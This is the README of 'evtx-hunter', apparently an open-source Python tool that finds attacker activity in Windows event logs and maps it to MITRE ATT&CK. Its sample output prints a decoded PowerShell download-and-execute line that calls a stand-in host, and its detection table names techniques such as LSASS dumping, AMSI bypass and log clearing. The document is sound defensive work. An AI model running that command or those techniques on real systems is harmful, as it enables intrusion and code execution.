# evtx-hunter

Find attacker activity in Windows event logs and map it to MITRE ATT&CK.
One Python file, no dependencies, Python 3.11 or newer.

## Try it

```
python make_sample.py sample.xml
python evtx_hunter.py sample.xml
```

```
Events read: 38  unreadable: 0

2026-03-10T22:00:45Z  HIGH      T1110.001  Password brute force
                      FIN-PC07.corp.example  event 4625  10 failed logons from 203.0.113.66 against 1 account(s): corp\administrator
2026-03-10T22:02:20Z  CRITICAL  T1078      Successful logon after password attack
                      FIN-PC07.corp.example  event 4624  CORP\administrator logged on from 203.0.113.66 (type 10)
2026-03-10T22:03:20Z  HIGH      T1059.001  Encoded PowerShell command
                      FIN-PC07.corp.example  event 4688  administrator ran decoded: IEX (New-Object Net.WebClient).DownloadString('http://files.example.test/a.ps1')
...
4 critical, 7 high, 1 medium.
```

## Use it on real logs

On Windows, export the logs from an administrator prompt and pass all of them at once:

```
wevtutil epl Security security.evtx
wevtutil epl System system.evtx
python evtx_hunter.py security.evtx system.evtx --csv findings.csv
```

`.evtx` files are read through `wevtutil`, so that step needs Windows. On Linux or macOS, pass logs already exported to XML.

## What it detects

| Source | Detection |
|---|---|
| 4625, 4624 | Brute force, password spraying, and a success from the same address afterwards |
| 4624 | RDP logon from a public address |
| 4688, Sysmon 1 | Encoded PowerShell (decoded for you), LSASS dumps, shadow copy deletion, certutil, mshta, BITS and more |
| 4104 | Download-and-execute scripts, AMSI bypass |
| 7045, 4697, 4698 | Suspicious services and scheduled tasks |
| 4720, 4728, 4732, 4756 | New accounts and admin group changes |
| 1102, 104 | Cleared logs |
| Sysmon 10 | Processes that opened LSASS memory |
| Defender 1116, 5001 | Malware found, protection turned off |

## Limits

- Windows does not log command lines (4688) or script blocks (4104) in full by default. Without those audit policies, the related rules stay silent.
- Drivers and services that legitimately run from a Temp folder are reported too.
- All events are held in memory. Split very large logs.

## Tests

`python -m unittest`

Event counts were also compared with `Get-WinEvent` on two real logs (541 and 3,413 events) and matched.

## License

[MIT](LICENSE)
